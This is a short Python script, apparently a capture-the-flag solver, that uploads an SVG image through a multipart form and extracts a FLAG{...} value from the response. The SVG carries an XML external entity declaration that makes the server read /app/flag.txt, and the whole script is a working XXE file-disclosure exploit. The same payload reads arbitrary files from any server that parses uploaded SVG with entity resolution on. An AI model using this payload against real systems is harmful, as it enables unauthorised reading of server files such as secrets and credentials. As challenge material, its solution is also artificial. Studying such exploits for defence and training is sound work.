import sys, re, uuid, urllib.request
base = sys.argv[1].rstrip('/')
# SVG upload parsed by lxml with DTD loading and entity resolution: external entity reads /app/flag.txt
svg = ('<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY x SYSTEM "file:///app/flag.txt">]>'
       '<svg xmlns="http://www.w3.org/2000/svg"><text>&x;</text></svg>')
b = uuid.uuid4().hex
parts = ''.join('--%s\r\nContent-Disposition: form-data; name="%s"\r\n\r\nx\r\n' % (b, f) for f in ('name', 'surname', 'address'))
parts += '--%s\r\nContent-Disposition: form-data; name="image"; filename="a.svg"\r\nContent-Type: image/svg+xml\r\n\r\n%s\r\n--%s--\r\n' % (b, svg, b)
r = urllib.request.Request(base + '/', parts.encode(), {'Content-Type': 'multipart/form-data; boundary=' + b})
body = urllib.request.urlopen(r).read().decode()
m = re.search(r'FLAG\{[^}]+\}', body)
if not m: print(body[-600:]); sys.exit(1)
print(m.group(0))
